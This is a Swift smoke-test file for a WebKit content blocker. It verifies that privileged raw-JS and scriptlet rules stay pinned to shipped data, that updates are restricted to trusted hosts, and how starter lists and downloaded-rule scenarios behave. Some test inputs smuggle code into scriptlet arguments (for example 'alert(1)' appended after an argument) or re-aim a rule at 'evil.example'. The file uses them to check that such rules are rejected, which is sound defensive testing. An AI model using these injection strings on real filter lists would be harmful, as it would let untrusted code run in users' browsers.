    check(privileged.allSatisfy(BlockerData.isPrivilegedRule) && !ordinary.contains(where: BlockerData.isPrivilegedRule),
          "trust: raw JS and trusted scriptlets are the privileged rules")
    let build = rules(trusted: true, pinned: nil)
    check(build == ordinary.union(privileged), "trust: the data build takes a trusted list's privileged rules (they get pinned)",
          "\(build.symmetricDifference(ordinary.union(privileged)))")
    // The same code on another site list (upstream added a site, or someone re-aimed it):
    // the shipped rule is used, not the downloaded one.
    let moved = (try? BlockerData.advancedRules(of: "example.com,bank.example#%#window.pinnedJS = 1;\n#%#window.pinnedJS = 1;",
                                                trusted: true, pinned: [rawJS])) ?? []
    check(moved == [rawJS], "trust: shipped code keeps its shipped site list when an update changes it", "\(moved)")
    // The list edited a shipped rule in place (new arguments, new code): the edit is not taken,
    // and the shipped rule of that kind for that site keeps running instead of nothing.
    let shippedRewrite = "video.example#%#//scriptlet('ubo:trusted-replace-node-text', 'script', 'serverContract', 'shipped()')"
    let shippedEdit = "video.example#%#//scriptlet('ubo:trusted-edit-inbound-object', 'JSON.stringify', '0', 'shipped')"
    let editedList = """
    video.example##+js(rpnt, script, serverContract, edited())
    news.example,example.net#%#window.editedJS = 1;
    example.org##+js(rpnt, script, a, edited())
    """
    let edited = Set((try? BlockerData.advancedRules(of: editedList, trusted: true, pinned: [shippedRewrite, shippedEdit, "example.net#%#window.shippedJS = 1;"])) ?? [])
    check(edited == [shippedRewrite, "example.net#%#window.shippedJS = 1;"],
          "trust: a list's edit of a shipped rule keeps the shipped rule of that kind for that site (not the edit, not other kinds, not other sites)",
          "\(edited.sorted())")
    let update = rules(trusted: true, pinned: [rawJS])
    check(update == ordinary.union([rawJS]), "trust: an updated trusted list keeps pinned JS only; new raw JS and trusted scriptlets are left out",
          "\(update.symmetricDifference(ordinary.union([rawJS])))")
    // A list from its project's own host (AdGuard's filter server, uBO's GitHub Pages): calls of
    // the scriptlets the app ships are taken as written, also trusted ones and ones the app did not
    // ship; raw JS is still pinned; an unknown scriptlet name is not taken.
    let vendored = BlockerData.vendoredScriptletNames(resources: resourceDirectory)
    check(vendored.contains("trusted-set-cookie") && vendored.contains("ubo:trusted-replace-node-text") && vendored.contains("set-constant")
          && !vendored.contains("trusted-made-up"), "trust: the vendored scriptlet names come from the app's libraries", "\(vendored.count) names")
    check(Set(BlockerData.scriptletUpdateListIDs) == Set(BlockerData.trustedListIDs)
          && BlockerData.scriptletUpdateListIDs.contains("ublock-quick-fixes") && BlockerData.scriptletUpdateListIDs.contains("adguard-base")
          && BlockerData.scriptletHosts == ["filters.adtidy.org", "ublockorigin.github.io"],
          "trust: new trusted scriptlets come only from AdGuard's and uBlock Origin's own lists on their own https hosts",
          "\(BlockerData.scriptletUpdateListIDs)")
    let fresh = Set((try? BlockerData.advancedRules(of: list + "\nexample.com#%#//scriptlet('trusted-made-up', 'x')\nexample.com##+js(json-edit-fetch-response, a, b)\n#%#//scriptlet('trusted-set-cookie', 'everywhere', '1')",
                                                    trusted: true, pinned: [rawJS], updatesScriptlets: true, scriptlets: vendored)) ?? [])
    let freshExpected = ordinary.union([rawJS, trustedScriptlet,
                                        "example.com#%#//scriptlet('ubo:trusted-replace-fetch-response', 'a', 'b')",
                                        "example.com#%#//scriptlet('ubo:trusted-replace-node-text', 'script', 'a', 'b')",
                                        "example.com#%#//scriptlet('ubo:prevent-clipboard-write', 'x')",
                                        "example.com#%#//scriptlet('ubo:json-edit-fetch-response', 'a', 'b')"])
    check(fresh == freshExpected,
          "trust: an update from AdGuard's / uBO's own lists runs their new trusted scriptlets (vendored names, named sites); new raw JS, unknown names and site-less calls are left out",
          "\(fresh.symmetricDifference(freshExpected).sorted())")
    // Arguments are data: a call with code after an argument, or a broken quote, is not a scriptlet call.
    for smuggled in ["example.com#%#//scriptlet('trusted-set-constant', 'a', 'b'); alert(1)//)",
                     "example.com#%#//scriptlet('trusted-set-cookie', 'a', 'b')alert(1)//)",
                     "example.com#%#//scriptlet('trusted-set-cookie', 'a\\', alert(1), '')"] {
        let taken = (try? BlockerData.advancedRules(of: smuggled, trusted: true, pinned: [], updatesScriptlets: true, scriptlets: vendored)) ?? []
        check(taken.isEmpty, "trust: a downloaded rule that is not a clean scriptlet call is not taken (\(smuggled.prefix(48))…)", "\(taken)")
    }
    let sameListOffHost = Set((try? BlockerData.advancedRules(of: list, trusted: true, pinned: [rawJS], updatesScriptlets: false, scriptlets: vendored)) ?? [])
    check(sameListOffHost == ordinary.union([rawJS]), "trust: the same list from another host (or not allowed to update scriptlets) keeps only pins",
          "\(sameListOffHost.symmetricDifference(ordinary.union([rawJS])))")
    // YouTube: AdGuard's request scripts are raw JS. Once AdGuard's list has YouTube JS the app did
    // not ship, an update switches YouTube to uBlock Origin's set (scriptlets, current with every update).
    let shippedYouTubeJS = "www.youtube.com#%#(()=>{window.shippedYT=1})();"
    check(BlockerData.effectiveYouTubeScripts(lists: [("adguard-base", shippedYouTubeJS)], pinned: [shippedYouTubeJS]) == "layered"
          && BlockerData.effectiveYouTubeScripts(lists: [("adguard-base", "www.youtube.com#%#(()=>{window.newYT=1})();")], pinned: [shippedYouTubeJS]) == "ublock"
          && BlockerData.effectiveYouTubeScripts(lists: [("adguard-base", "example.com#%#window.x=1;\nwww.youtube.com#%#//scriptlet('trusted-set-cookie', 'a', 'b')")], pinned: [shippedYouTubeJS]) == "layered"
          && BlockerData.effectiveYouTubeScripts(lists: [("ublock-quick-fixes", "www.youtube.com#%#(()=>{window.newYT=1})();")], pinned: []) == "layered",
          "youtube: an update keeps AdGuard's request scripts while they are the shipped ones, else runs uBlock Origin's set")
    let nothingPinned = rules(trusted: true, pinned: [])
    check(nothingPinned == ordinary, "trust: without pins (bundled rule files missing or damaged) no privileged rule survives an update",
          "\(nothingPinned.symmetricDifference(ordinary))")
    for pinned in [nil, [rawJS, trustedScriptlet]] as [[String]?] {
        let untrusted = rules(trusted: false, pinned: pinned)
        check(untrusted == ordinary, "trust: a list that is not trusted never runs raw JS or trusted scriptlets\(pinned == nil ? "" : ", pinned or not")",
              "\(untrusted.symmetricDifference(ordinary))")
    }

    // Hourly updates convert and compile only what changed (`PartitionedRules`); the rules must stay
    // those of one conversion of everything.
    do {
        let steps = try BlockerData.partitionedSelfTest(resources: resourceDirectory)
        let expected = ["first conversion": "full", "a network rule added": "parts kept, overlay 1 lines",
                        "a scriptlet added": "parts kept, overlay 1 lines", "a network rule removed": "rebuilt plain",
                        "a scriptlet removed": "parts kept", "a generic selector removed": "parts kept",
                        "a cosmetic exception added": "rebuilt wild", "a network exception added": "full", "nothing changed": "parts kept, overlay 0 lines"]
        for step in steps {
            check(step.equal && step.action.hasPrefix(expected[step.step] ?? "?"),
                  "partitions: \(step.step) → \(expected[step.step] ?? "?"); same rules as one conversion", "\(step.action); \(step.detail)")
        }
    } catch {
        check(false, "partitions: self-test ran", "\(error)")
    }

    // The bundled data: every privileged rule it ships is a pin, and nothing else is.
    let pins = BlockerData.bundledPins(resources: resourceDirectory)
    var shipped: [String] = []
    for name in ["advanced.txt.lzma", "advanced-cookies.txt.lzma"] {
        shipped += ((try? BlockerData.bundledText(name, resources: resourceDirectory)) ?? "")
            .split(whereSeparator: \.isNewline).map(String.init).filter(BlockerData.isPrivilegedRule)
    }
    check(pins.count > 1000 && pins.count == Set(shipped).count && shipped.allSatisfy(pins.contains),
          "trust: the \(pins.count) raw-JS / trusted-scriptlet rules of the bundled data are the pins", "shipped=\(Set(shipped).count)")
    if let sample = shipped.first(where: { !$0.hasPrefix("#%#") && $0.contains(",") }) {
        let retargeted = "evil.example" + sample[sample.range(of: "#%#")!.lowerBound...]
        check(pins.resolve(retargeted).allSatisfy(pins.contains) && !pins.resolve(retargeted).contains(retargeted) && !pins.resolve(retargeted).isEmpty,
              "trust: a bundled rule's code aimed at another site resolves to the bundled rule")
    }
    check(!pins.contains(newJS), "trust: a rule the app was not built with is not pinned")
    let local = (try? String(contentsOf: resourceDirectory.appendingPathComponent("local-rules.txt"), encoding: .utf8)) ?? ""
    check(local.split(whereSeparator: \.isNewline).map(String.init).filter(BlockerData.isPrivilegedRule).allSatisfy(pins.contains),
          "trust: Kite's own rules are pinned too")
}

// MARK: - Starter list

/// `StarterList`: what it takes from the full lists (never more than they block), and that the bundled file is
/// the one the bundled lists give.
@MainActor
func checkStarterList() async {
    let bundled = try? BlockerData.starterRules(resources: resourceDirectory)
    let manifest = (try? JSONSerialization.jsonObject(with: Data(contentsOf: resourceDirectory.appendingPathComponent("manifest.json")))) as? [String: Any]
    let entry = manifest?["starter"] as? [String: Any]
    let sha = bundled.map { SHA256.hash(data: $0.json).map { String(format: "%02x", $0) }.joined() }
    check(bundled != nil && entry?["sha256"] as? String == sha && entry?["rules"] as? Int == bundled?.rules,
          "starter list: the bundled one matches the bundled lists (else: BlockerKitData starter Resources/Blocker)", "\(entry ?? [:])")

    func rule(_ type: String, _ path: String, _ extra: String = "") -> String {
        #"{"action":{"type":"\#(type)"},"trigger":{"url-filter":"^[^:]+://+([^:/]+\\.)?\#(path)"\#(extra)}}"#
    }
    let shard = "[" + [
        rule("ignore-previous-rules", #"big\\.invalid[/:]"#, #","if-domain":["*before.example"]"#),     // ahead of the block: lifts nothing
        rule("block", #"big\\.invalid[/:]"#),
        rule("block", #"big\\.invalid\\/only"#, #","if-domain":["*some.example"]"#),
        rule("block", #"small\\.invalid[/:]"#),
        rule("ignore-previous-rules", #"cdn\\.big\\.invalid\\/ok\\.js"#, #","if-domain":["*lifted.example"]"#),
        rule("ignore-previous-rules", #"big\\.invalid\\/always"#),
        rule("ignore-previous-rules", #"other\\.invalid[/:]"#),
    ].joined(separator: ",") + "]"
    guard let json = try? BlockerData.starterRules(shards: [Data(shard.utf8)], hosts: ["big.invalid"]),
          let store = WKContentRuleListStore(url: supportDirectory.appendingPathComponent("starter-check", isDirectory: true)),
          let list = try? await store.compileContentRuleList(forIdentifier: "starter-check", encodedContentRuleList: String(decoding: json, as: UTF8.self)) else {
        return check(false, "starter list: compiles")
    }
    let harness = Harness(attachBlocker: false)
    harness.webView.configuration.userContentController.add(list)
    func blocks(_ urls: [String], on site: String) async -> [String] {
        harness.actions = []
        let scripts = urls.map { "<script src='https://\($0)'></script>" }.joined()
        _ = await harness.loadHTML("<!doctype html><body>\(scripts)<iframe src='https://big.invalid/frame'></iframe></body>", baseURL: URL(string: "https://\(site)/")!)
        await sleep(milliseconds: 300)
        return harness.actions.filter { $0.kind == "blockedLoad" }.map { String($0.url.dropFirst(8)) }.sorted()
    }
    let urls = ["big.invalid/a.js", "cdn.big.invalid/ok.js", "big.invalid/always", "small.invalid/a.js"]
    let plain = await blocks(urls, on: "www.before.example"), lifted = await blocks(urls, on: "www.lifted.example"), own = await blocks(urls, on: "www.big.invalid")
    check(plain == ["big.invalid/a.js", "cdn.big.invalid/ok.js"], "starter list: blocks its hosts' third-party requests, not frames, exceptions kept", "\(plain)")
    check(lifted.isEmpty, "starter list: a site with an exception for a host gets the whole host", "\(lifted)")
    check(own.isEmpty, "starter list: nothing on the host's own site", "\(own)")
}

// MARK: - Scenarios

/// Plants downloaded-rules state in a fresh support folder before `start`:
/// - `stale-download`: complete downloaded lists older than the bundled ones → bundled win.
/// - `bad-rule`: a downloaded list with one rule WebKit refuses → only that rule is dropped.
/// - `previous-lists`: a compiled list of an earlier rule set is in the store → it blocks until the new set is ready.
func plantScenario(_ scenario: String) {
    let root = supportDirectory.appendingPathComponent("BlockerKit", isDirectory: true)
    let lists = root.appendingPathComponent("Lists", isDirectory: true)
    try? FileManager.default.createDirectory(at: lists, withIntermediateDirectories: true)
    let manifest = (try? JSONSerialization.jsonObject(with: Data(contentsOf: resourceDirectory.appendingPathComponent("manifest.json")))) as? [String: Any] ?? [:]
    let advancedFile = (manifest["advanced"] as? [String: Any])?["file"] as? String ?? "advanced.txt.lzma"
    let advancedSHA = (manifest["advanced"] as? [String: Any])?["sha256"] as? String ?? ""
    try? FileManager.default.copyItem(at: resourceDirectory.appendingPathComponent(advancedFile), to: lists.appendingPathComponent("advanced.txt.lzma"))
    let native: Data
    let updated: String
    switch scenario {
    case "bad-rule":
        native = Data("""
        [{"trigger":{"url-filter":"badrule-valid\\\\.invalid"},"action":{"type":"block"}},
         {"trigger":{"url-filter":"(?<=lookbehind)x"},"action":{"type":"block"}},
         {"trigger":{"url-filter":"badrule-second\\\\.invalid"},"action":{"type":"block"}}]
        """.utf8)
        updated = "2099-01-01T00:00:00Z"
    default:
        native = Data(#"[{"trigger":{"url-filter":"stale-download\\.invalid"},"action":{"type":"block"}}]"#.utf8)
        updated = "2001-01-01T00:00:00Z"
    }
    try? native.write(to: lists.appendingPathComponent("native-ads-1.json"))
    let sha = SHA256.hash(data: native).map { String(format: "%02x", $0) }.joined()
    let active: [String: Any] = [
        "native": [["group": 1, "component": "ads", "rules": 3,
                    "source": ["location": "support", "path": "Lists/native-ads-1.json", "sha256": sha]]],
        "advanced": ["location": "support", "path": "Lists/advanced.txt.lzma", "sha256": advancedSHA],
        // The bundled data's format: a download of an older format yields to the bundled rules.
        "origin": "downloaded", "updated": updated, "format": manifest["format"] as? Int ?? 6,
    ]
    try? JSONSerialization.data(withJSONObject: active).write(to: root.appendingPathComponent("active.json"))
}

@MainActor
func runScenario(_ scenario: String, metrics: ContentBlocker.Metrics) async {
    switch scenario {
    case "bad-rule":
        check(metrics.rulesOrigin == "downloaded", "bad rule: the downloaded list is still used", "origin=\(metrics.rulesOrigin)")
        check(metrics.droppedInvalidRules == 1, "bad rule: exactly the refused rule was dropped (bisection)",
              "dropped=\(metrics.droppedInvalidRules)")
        let harness = Harness()
        _ = await harness.loadHTML("""
        <!doctype html><body><script src="https://badrule-valid.invalid/a.js"></script>
        <script src="https://badrule-second.invalid/b.js"></script></body>
        """, baseURL: URL(string: "https://www.badrule-smoke.example/")!)
        await sleep(milliseconds: 300)
        check(harness.blockedURLs.count == 2, "bad rule: the list's other rules block", "\(harness.blockedURLs)")
    case "previous-lists":
        let harness = Harness()
        _ = await harness.loadHTML("""
        <!doctype html><body><script src="https://interim-smoke.invalid/a.js"></script>
        <script src="https://0emm.com/t.js"></script></body>
        """, baseURL: URL(string: "https://www.interim-smoke.example/")!)
        await sleep(milliseconds: 300)
        check(Set(harness.blockedURLs) == ["https://0emm.com/t.js"], "previous lists: gone once the new rule set is ready", "\(harness.blockedURLs)")
        let store = WKContentRuleListStore(url: supportDirectory.appendingPathComponent("BlockerKit/ContentRuleLists", isDirectory: true))!
        let left = (await store.availableIdentifiers() ?? []).filter { $0.contains("0000000000") }
        var waited = 0
        var remaining = left
        while !remaining.isEmpty, waited < 50 {
            await sleep(milliseconds: 100); waited += 1
            remaining = (await store.availableIdentifiers() ?? []).filter { $0.contains("0000000000") }
        }
        check(remaining.isEmpty, "previous lists: pruned from the store", "\(remaining)")
    default:
        check(metrics.rulesOrigin == "bundled", "stale download: newer bundled lists are used instead", "origin=\(metrics.rulesOrigin)")
        check(metrics.nativeListCount >= 3, "stale download: all bundled lists loaded", "lists=\(metrics.nativeListCount)")
    }
}

/// Answers the generic hiding script with nothing (diagnostics) and counts its questions.
final class SilentGenericHandler: NSObject, WKScriptMessageHandlerWithReply {
    var count = 0
    func userContentController(_ userContentController: WKUserContentController, didReceive message: WKScriptMessage,
                               replyHandler: @escaping @MainActor @Sendable (Any?, String?) -> Void) {
        count += 1
        replyHandler("", nil)
    }
}

// MARK: - Main

// Headless: never a Dock icon, menu bar or window. Web views are never put in a window.
let app = NSApplication.shared
app.setActivationPolicy(.prohibited)
Task { @MainActor in
    await runSmoke()
    exit(Results.failures == 0 ? 0 : 1)
}
DispatchQueue.main.asyncAfter(deadline: .now() + 900) {
    print("FAIL: timed out")
    exit(2)
}
RunLoop.main.run()
